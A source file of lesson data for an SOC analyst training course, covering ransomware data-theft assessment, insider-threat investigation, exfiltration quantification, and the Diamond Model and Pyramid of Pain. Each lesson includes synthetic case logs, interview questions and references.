  the "LIKELY" from hour 1 upgraded to "CONFIRMED" by
  evidence assembled over 72h.

METHOD NOTE: this is the exfiltration-analysis lesson (next)
  applied under ransomware pressure — same discipline,
  higher stakes.`,
        fields: [
          { name: 'the 3-source volume agreement', meaning: 'independent telemetry converging: the confidence that single-source claims cannot have' },
          { name: 'leak-site possession proof', meaning: 'external confirmation upgrading assessments: the adversary asserting possession is evidence' },
          { name: 'the LIKELY→CONFIRMED progression', meaning: 'calibrated language evolving with evidence — hour-1 uncertainty honestly carried to day-3 confirmation' },
        ],
        proves: 'The double-extortion assessment methodology: multi-source volume accounting feeding the legal notification decision',
        doesNotProve: 'Complete file-level inventory of what was taken — volume + sample tree + categories; the exact-file list requires the actor\'s cooperation or the leaked archive',
        correlateWith: ['counsel and the notification decision', 'leak-site monitoring (ongoing)', 'the staging-bucket takedown request'],
      },
    ],
    interview: [
      'Walk me through your first hour of a ransomware event — and why segment isolation beats per-host containment.',
      'How do you verify backup integrity beyond "the backups exist"?',
      'How do you assess data theft for the notification decision? Name your evidence sources.',
    ],
    refs: [
      { label: 'CISA #StopRansomware Guide (multi-agency)', note: 'the authoritative playbook structure this lesson operationalizes' },
      { label: 'NIST IR 8374 — Ransomware Risk Management', note: 'the framework view: what "prepared" means before the first hour' },
    ],
    summary: {
      keyPoints: [
        'First hour: segment isolation, backup verification (the attacker\'s first target), representative evidence capture, war room.',
        'Proportionate forensics under fire: documented tradeoffs beat abandoned thoroughness.',
        'Decryption options and negotiation are executive/legal decisions fed by your facts.',
        'Double extortion assessment: multi-source volume accounting (SRUM, flows, cloud audit) + leak-site possession.',
      ],
      next: 'Next: insider threat investigation — HR-collaborative casework where evidence discipline meets human complexity.',
    },
  },

  'l2-20': {
    intro: 'Insider cases are the most sensitive work an L2 does: the suspect has rights, the investigation has legal constraints, and the evidence is often legitimate access used for illegitimate ends. The discipline: document authorized-versus-suspicious access with the same rigor as external cases, work through HR/legal channels from the start, and keep the case scoped to observable facts rather than intentions. The on-shift problem: run an insider investigation that would survive an employment tribunal AND catch the exfiltration.',
    prereqs: ['l2-12', 'l2-11'],
    baseline: [
      { context: 'Legitimate-access boundaries', normal: 'Employees accessing resources their role plausibly needs; after-hours access explained by work patterns', suspicious: 'Role-inappropriate bulk access (engineering reading legal archives), access immediately after resignation notice, systematic access outside any work pattern', note: 'The insider signal is CONTEXT mismatch, not the access itself: the same read is routine for one role and theft for another' },
      { context: 'Investigation authorization', normal: 'Insider cases opened with HR + legal sign-off; scope reviewed as it expands; privacy requirements honored', suspicious: 'SOC-only monitoring of named employees; scope creep beyond the authorized question; findings discussed informally', note: 'The authorization chain is the case\'s legal foundation: evidence gathered outside it may be unusable AND unfair' },
      { context: 'Exit-window activity', normal: 'Notice-period work transitions, handover documentation, expected project archiving', suspicious: 'Personal-storage uploads, mass downloads of IP-heavy directories, USB activity spikes, forwarded correspondence in the final days', note: 'The final-two-weeks pattern is the classic insider case: legitimate access, illegitimate destination' },
    ],
    evidence: [
      {
        label: 'A context-mismatch case, evidence-first', source: 'Case log (synthetic training data)',
        kind: 'other',
        content: `CASE (opened WITH HR+legal authorization, synthetic):
SUBJECT: engineer, 30-day notice period, product team

EVIDENCE CHRONOLOGY (all UTC, sources cited):
 D-21  resignation submitted (HR record)
 D-14  file-access audit: 4,100 files read from
       /design-archive (3-year access history: 12 files total;
       role: current-product, not archive)
 D-14  personal-cloud client installed (endpoint telemetry)
 D-13  uploads begin: 2-6 GB/night, 23:00-02:00, personal
       cloud domain (proxy + DLP correlation)
 D-9   USB writes: 14 files, design-review formats (EDR)
 D-2   email: 6 attachments to personal address, none flagged
       by existing DLP (formats outside policy)

ACCESS-CONTEXT ANALYSIS (the core of the case):
  The reads are AUTHORIZED (his credentials, his permissions).
  The theft evidence is CONTEXT + DESTINATION: archive-role
  mismatch (4,100 vs 12 lifetime), off-hours rhythm, personal
  destinations. Written exactly so — never "he stole" but
  "accessed X at volume Y inconsistent with role history,
  transferred to personal destinations Z".

LEGAL REVIEW POINT: consistent with policy-violation evidence;
  IP-quantification for counsel: ~14 GB design-archive content
  (file-class breakdown attached).`,
        fields: [
          { name: 'D-14 access-history contrast', meaning: 'the context mismatch quantified: 4,100 reads vs 12 lifetime — role history IS the baseline' },
          { name: 'off-hours + personal destinations', meaning: 'the destination half of the case: authorized access, unauthorized endpoint' },
          { name: 'the access-context paragraph', meaning: 'the phrasing discipline: observable facts with comparisons, never intent-language' },
          { name: 'LEGAL REVIEW POINT', meaning: 'the case delivers quantification FOR counsel; judgment stays in its lane' },
        ],
        proves: 'An insider case built on access-context mismatch with tribunal-safe phrasing throughout',
        doesNotProve: 'Intent or future use — insider cases establish what was accessed/transferred; motive is HR/legal territory',
        correlateWith: ['HR/legal channel (the authorization spine)', 'DLP and proxy records', 'the exit-window timeline'],
      },
      {
        label: 'What makes insider evidence admissible-and-fair', source: 'Training reference (synthetic training data)',
        kind: 'other',
        content: `INSIDER-CASE EVIDENCE RULES (the checklist):

BEFORE collecting:
 [1] authorization: HR + legal sign-off for the named-subject
     monitoring (the ordinary SOC charter does NOT cover it)
 [2] scope definition: the question authorized, stated in
     writing; expansion requires new sign-off
 [3] privacy mapping: which data sources are in-scope given
     employment law and policy (varies by jurisdiction)

WHILE collecting:
 [4] facts only: access volumes, times, destinations — never
     speculation about motive in the record
 [5] comparisons not labels: "4,100 vs 12 lifetime" not
     "suspicious reading spree"
 [6] chain of custody: same rigor as external incidents;
     employment disputes get legal review too

IN the finding:
 [7] alternative explanations honestly addressed (handover
     work? project archiving? — asked and answered with
     evidence, or flagged as unexcluded)
 [8] quantification for decisions: volumes, classifications,
     value-relevant groupings — the HR/legal decision inputs

THE TWO FAILURES THIS PREVENTS: (a) the inadmissible case —
good evidence gathered outside authorization, unusable;
(b) the unfair case — pattern-matched suspicion without
context analysis, ruining careers on noise.`,
        fields: [
          { name: '[1]-[3] the before-list', meaning: 'authorization and scope FIRST: the legal foundation that makes everything after it usable' },
          { name: '[4]-[5] facts-not-motive', meaning: 'the record states observables with comparisons; intent-language is excluded by discipline' },
          { name: '[7] alternative explanations', meaning: 'the fairness mechanism: handover/archive explanations asked and answered IN the record' },
        ],
        proves: 'The process that yields both effective and defensible insider casework',
        doesNotProve: 'That following the rules guarantees outcomes — they guarantee the CASE is usable and fair; findings depend on evidence',
        correlateWith: ['HR/legal channels', 'employment counsel for jurisdiction specifics', 'the DLP/endpoint records'],
      },
    ],
    interview: [
      'What makes insider-case evidence different from external-incident evidence — name the three before-collection steps.',
      'How do you phrase an insider finding? Give the pattern and the forbidden phrasing.',
      'How do you address the innocent explanation (handover work) in the record?',
    ],
    refs: [
      { label: 'NIST SP 800-53 — control families for insider threat programs (AT/PS families; program guidance in NIST SP 800-161-class supply-chain and insider literature)', note: 'the program framework context for the SOC\'s role' },
      { label: 'CERT Insider Threat Center — Common Sense Guide to Mitigating Insider Threats', note: 'the canonical practice guide for the human-and-evidence balance' },
    ],
    summary: {
      keyPoints: [
        'Insider signal = context mismatch (role history, work pattern) + destination (personal endpoints), never access alone.',
        'Authorization first: HR + legal sign-off defines scope; expansion requires new sign-off.',
        'Facts with comparisons, never motive-language; alternatives addressed honestly in the record.',
        'Deliverables are quantifications for HR/legal decisions — judgment stays in its lane.',
      ],
      next: 'Next: data exfiltration analysis — measuring what left the building with the rigor that withstands challenge.',
    },
  },

  'l2-21': {
    intro: '"Data was exfiltrated" is the most expensive sentence in incident response — it triggers notification obligations, customer communication and regulatory scrutiny. L2\'s job is to make that sentence, or its negation, EARNED: multi-source volume accounting, channel analysis, temporal correlation, and honest uncertainty bounds. The on-shift problem: quantify egress against baseline, attribute it to processes/identities, and distinguish routine sync from staged theft with numbers, not impressions.',
    prereqs: ['l2-03', 'l2-16'],
    baseline: [
      { context: 'Egress volume per host', normal: 'Diurnal rhythm: work-hours bursts, backup/sync patterns, evening quiet; consistent week over week', suspicious: 'Sustained flat uploads at 2-4x baseline for the host\'s role; transfer curves with no human rhythm (constant-rate, off-hours, or precisely-bounded sessions)', note: 'Baseline per HOST-ROLE, not per host: an engineering build machine\'s normal dwarfs a reception workstation\'s anomaly' },
      { context: 'Destination analysis', normal: 'Known sync/backup/CDN endpoints, corporate SaaS, sanctioned transfer partners', suspicious: 'Personal-cloud storage domains, raw-IP destinations, VPS ranges, newly-registered domains, or unusual regions for the role', note: 'Volume + destination together: large volume to known sync is a policy question; large volume to personal storage is a case' },
      { context: 'Process/identity attribution', normal: 'Egress attributed to expected binaries: sync clients, backup agents, browsers during use, CI pipelines', suspicious: 'Egress from recently-dropped binaries, renamed processes, archiving-then-uploading sequences (compress → transfer), or interactive sessions at odd hours', note: 'The compress-then-upload pattern is exfil preparation: archive creation visible on the endpoint BEFORE the transfer spike' },
    ],
    evidence: [
      {
        label: 'The exfiltration math, source by source', source: 'Case analysis (synthetic training data)',
        kind: 'netflow',
        content: `QUESTION: how much data left via host X, and can we
bound it defensibly?

SOURCE 1 — PERIMETER FLOWS (the outer bound):
  72h window, host 10.10.24.31, ALL egress: 2.1 GB
  of which to known-corporate destinations: 1.6 GB
  to everything else: 512 MB over 9 sessions
  largest single session: 384 MB (23:04-23:52, personal-cloud
  domain, constant rate)

SOURCE 2 — PROXY (the named-destination layer):
  the same 512 MB: 448 MB personal-cloud-1, 38 MB file-share-2,
  26 MB misc; TLS for all (content not proxy-visible)

SOURCE 3 — ENDPOINT (the attribution layer):
  Sysmon 3 by process: personal-cloud-1 uploads from
  "cloudsync.exe" (installed D-1, unsigned, user-path);
  archive files created D-1 23:01 (compress-before-upload
  pattern), 412 MB of .7z in Temp at 23:03
  SRUM historical (30d): same host NEVER exceeded 180 MB/day
  before this window

THE BOUNDED FINDING (as written for the case):
  Exfiltration CONFIRMED: 448 MB to personal storage via
  recently-installed unsigned client, preceded by 412 MB of
  archive creation (content class: project documents per
  file-listing of the archives). Outer bound incl. unknown
  channels: 512 MB. Sources agree within 12%.
  NOT ESTABLISHED: content of the 38 MB file-share-2 session
  (TLS; no endpoint attribution found — flagged, unattributed).`,
        fields: [
          { name: 'outer bound → named destinations → attribution', meaning: 'the three-layer narrowing: total egress, where it went, which process — each layer a different source' },
          { name: 'the SRUM baseline contrast', meaning: '30-day history (180 MB/day max) vs 448 MB in one night: the number that makes "anomalous" undeniable' },
          { name: 'compress-before-upload', meaning: 'the preparation signature: archive creation timestamps preceding transfer spikes' },
          { name: 'NOT ESTABLISHED line', meaning: 'the honest residual: 38 MB unattributed stays flagged, not silently rounded away' },
        ],
        proves: 'Exfiltration quantified with multi-source agreement and explicit uncertainty bounds — the defensible version of the expensive sentence',
        doesNotProve: 'The exact content list of what left (TLS + archive inventory gives classes, not a verified manifest) — the finding says so',
        correlateWith: ['the archive file listing (content classes)', 'notification decision inputs for counsel', 'the personal-cloud account (legal process, not technical)'],
      },
      {
        label: 'The innocent lookalike — sync traffic done properly', source: 'Case review (synthetic training data)',
        kind: 'other',
        content: `COUNTER-CASE (the analysis that PREVENTED a false claim):

ALERT: host uploads 6.2 GB in 24h (volume threshold).

THE ANALYSIS BEFORE ANY EXFIL CLAIM:
 1. destination: corporate-sanctioned sync service (domain on
    the approved list — verified against policy, not memory)
 2. attribution: syncclient.exe — the standard, signed,
    centrally-managed binary (hash verified against the
    deployment manifest)
 3. rhythm: work-hours bursts, correlate with 214 file-edit
    events in the same window (someone was WORKING)
 4. content class: design assets, consistent with the role
 5. baseline: this host did 5.8 GB the previous Tuesday (a
    project sync day — same pattern, same destination)
 6. trigger context: new project folder shared to the team
    that morning (IT ticket confirms)

FINDING: volume anomaly EXPLAINED — sanctioned sync of a new
project share by the legitimate client. Closed BENIGN with
the six-point analysis attached.

THE LESSON (written into the team's pattern library):
"volume thresholds alert on GB; analysis proves or disproves
with destination + attribution + rhythm + baseline. The
alert is the start of the work, never the finding."`,
        fields: [
          { name: 'the six-point structure', meaning: 'destination, attribution, rhythm, content class, baseline, trigger context: the exfil-analysis checklist in action' },
          { name: 'verified against policy, not memory', meaning: 'approved-list claims get checked against the actual list — the small step that separates analysis from assumption' },
          { name: 'THE LESSON', meaning: 'the pattern-library habit: benign cases generate the documentation that prevents the next false claim' },
        ],
        proves: 'The same analytical rigor that confirms exfiltration also PREVENTS false exfiltration claims',
        doesNotProve: 'That this host is forever clean — it proves this event; the next alert gets the same analysis',
        correlateWith: ['the sanctioned-service policy list', 'the IT ticket for the share', 'the team pattern library'],
      },
    ],
    interview: [
      'Walk me through quantifying exfiltration with multiple sources — the layers and what each contributes.',
      'What is the compress-before-upload signature, and where does it appear first?',
      'A volume alert fires. Give me the six-point analysis you run before writing any exfiltration claim.',
    ],
    refs: [
      { label: 'MITRE ATT&CK — Exfiltration Over Web Service / Exfiltration Over C2 Channel technique pages', note: 'the channel taxonomy behind destination analysis' },
      { label: 'NIST SP 800-53 — AU family and DLP guidance; NIST SP 800-137 continuous monitoring', note: 'the control context for egress visibility' },
    ],
    summary: {
      keyPoints: [
        'Exfiltration claims are earned: outer bound (flows) → destinations (proxy) → attribution (endpoint), sources agreeing.',
        'Baselines are per host-role over 30+ days; anomalies are ratios against that, never absolute sizes.',
        'Compress-before-upload is the preparation signature on the endpoint; transfer curves show machine rhythm.',
        'The same six-point analysis prevents false claims — benign explanations get the same rigor as confirmations.',
      ],
      next: 'Next: the analysis frameworks that organize all of this — the Diamond Model and the Pyramid of Pain — and how L2 uses each daily.',
    },
  },

  'l2-14': {
    intro: 'Two models organize everything this course taught: the Diamond Model structures every event into adversary-capability-infrastructure-victim (and forces you to fill each corner), and the Pyramid of Pain ranks indicators by how much they hurt the attacker to change. L2 uses both daily: Diamond for completeness in analysis and for clustering events into campaigns; the Pyramid for prioritizing detection and blocking work. The on-shift problem: apply both as working tools, not wall art.',
    prereqs: ['l2-04', 'l2-23'],
    baseline: [
      { context: 'Diamond completeness in case records', normal: 'Every analyzed event documents all four corners with evidence; unknown corners marked as unknown with next steps', suspicious: 'Diamonds with two filled corners (infrastructure + victim from the alert) and two assumed corners (adversary/capability guessed) — the model decorating rather than disciplining', note: 'The value is the EMPTY corners: they are the explicit work plan, and guessing to fill them is worse than leaving them honestly open' },
      { context: 'Campaign clustering', normal: 'Events grouped by shared corners (same infrastructure family + capability) into activity clusters with cluster IDs', suspicious: 'Everything with the same malware family merged into one "campaign" (capability-only clustering, the weakest axis)', note: 'Cluster on the strongest available corners — infrastructure + capability together — and treat capability-only groupings as hypotheses' },
      { context: 'Pyramid-informed blocking decisions', normal: 'Hash/IP/domain blocking recognized as cheap-for-attacker (low pain) but still deployed for hygiene; behavioral detections prioritized as the durable layer', suspicious: 'The SOC reporting "coverage" that is 90% hash-based; or refusing to deploy low-pain indicators at all because "they just rotate"', note: 'Both pyramid failures exist: over-relying on the base, and disdaining it — the base is cheap for you too, and it catches commodity waves' },
    ],
    evidence: [
      {
        label: 'One event, one diamond — the discipline in a template', source: 'Case documentation (synthetic training data)',
        kind: 'other',
        content: `DIAMOND RECORD — event group INC-2262-E4 (synthetic)

ADVERSARY (the actor):
  UNKNOWN at operator level. Campaign-level: "ExampleLoader
  finance campaign" per converging vendor reporting (2 sources)
  + our config campaign-id (H3x0R matches public reporting).
  -> NEXT STEP: CTI handoff for actor-level work; NOT a
  blocking gap for response decisions.

CAPABILITY (the TTPs):
  phishing (finance-themed lures) -> macro execution ->
  ExampleLoader v2 -> rundll32 proxy execution -> Run-key +
  task + WMI persistence stack -> C2 with 720s sleep.
  Evidence: Sysmon chains + sandbox + config extraction.

INFRASTRUCTURE (what they operate):
  cdn-stats-example.net + 203.0.113.99 (primary C2),
  198.51.100.44 (backup), registrar+proxy+naming pattern
  (the cluster keys from the infrastructure lesson).
  Evidence: passive DNS, RDAP, config.

VICTIM (who/what was hit):
  finance workstations (2), finance mailboxes (4 targets,
  2 compromised), the finance share (read-access audit).
  Evidence: mail gateway, IdP, endpoint audit.

META: relationship to other events: E4 clusters with E1-E3
(shared infrastructure + capability); victim-branch: the
BEC track (INC-2263) shares the phishing delivery but NOT
the loader — separate capability, possibly separate actor:
CLUSTER SPLIT, documented.`,
        fields: [
          { name: 'each corner with evidence', meaning: 'the four corners each carry their sources — no corner filled by vibes' },
          { name: 'UNKNOWN with next step', meaning: 'the adversary corner honestly open with its handoff path: the model as work plan' },
          { name: 'the cluster split note', meaning: 'diamond comparison making decisions: shared delivery ≠ same campaign; the split is analysis output' },
        ],
        proves: 'Diamond as enforced completeness + clustering discipline — every corner evidenced or explicitly open',
        doesNotProve: 'That filling the model equals understanding — it structures knowns and unknowns; the analysis still has to be done per corner',
        correlateWith: ['the case\'s evidence index (all four corners cite it)', 'CTI handoff package (adversary corner)', 'the campaign cluster registry'],
      },
      {
        label: 'The Pyramid — investing detection effort where it hurts them', source: 'Detection-strategy note (synthetic training data)',
        kind: 'other',
        content: `PYRAMID LEVEL      COST TO ATTACKER      OUR INVESTMENT DECISION
(hash)             ~zero (recompile)     auto-block lists; cheap
                                         hygiene; never "coverage"
(IP address)       low (re-provision)    egress blocks for active
                                         C2; expires fast
(domain)           low-medium            DNS-layer monitoring;
                                         pattern watch (the
                                         registrar+naming cluster)
(network/          medium (re-tool)      JA3-class fingerprints;
host artifacts)                          task-name and pipe-
                                         convention detections
(TTPs)             HIGH (retrain/re-plan) behavioral chains:
                                         office->script->Temp->
                                         proxy-exec; search-burst
                                         recon; compress-then-
                                         upload

DECISION MADE FROM THIS TABLE (this quarter):
 60% of new detection-engineering effort on TTP-level chains,
 30% on artifacts (fingerprints/conventions), 10% on base
 maintenance (feeds/blocks).
 JUSTIFICATION: our adversaries (finance-targeting per the
 diamond clustering) re-tool infrastructure weekly but have
 used the same capability chain for 3 quarters — the TTP
 layer is where WE are stable and THEY are not.

THE ANTI-PATTERN THIS PREVENTS: "100% coverage" dashboards
built on hash+IP counts — cheap for us, cheaper for them.`,
        fields: [
          { name: 'the cost column', meaning: 'the pyramid\'s actual meaning: attacker pain per level — the economics of detection' },
          { name: 'the investment split', meaning: 'a real budget decision derived from pyramid logic + adversary observation' },
          { name: 'the anti-pattern callout', meaning: 'why base-level metrics mislead: they measure OUR effort, not THEIR cost' },
        ],
        proves: 'The pyramid as a resource-allocation tool tied to observed adversary economics',
        doesNotProve: 'That TTP detections are easy — they are the most expensive to build and tune; the table says where value lives, not that it is free',
        correlateWith: ['the diamond clustering (what THIS adversary re-tools vs reuses)', 'detection backlog and its effort tracking'],
      },
    ],
    interview: [
      'Draw the Diamond Model. What is the analytical value of an empty corner?',
      'Why does capability-only clustering produce weak campaigns? What do you cluster on instead?',
      'Walk me through the Pyramid and a detection-budget decision you would derive from it.',
    ],
    refs: [
      { label: 'Caltagirone, Pendergast, Betz — The Diamond Model of Intrusion Analysis (2013)', note: 'the original paper — the four corners and the clustering axioms' },
      { label: 'David J. Bianco — The Pyramid of Pain (2013, Detectors & Preventors blog / RSA presentation)', note: 'the original ranking and its detection-economics insight' },
    ],
    summary: {
      keyPoints: [
        'Diamond = enforced completeness: four corners evidenced or explicitly open; empty corners are the work plan.',
        'Cluster campaigns on strong corners (infrastructure + capability); capability-only groups are hypotheses.',
        'Pyramid = detection economics: invest where attacker pain is highest (TTPs), keep the base as cheap hygiene.',
        'Both models are working tools in the case record — not posters.',
      ],
      next: 'This completes SOC-201. SOC-301 takes you to L3: hunting methodology, campaign analysis, detection engineering and the senior-analyst judgment this course has been building toward.',
    },
  },
}
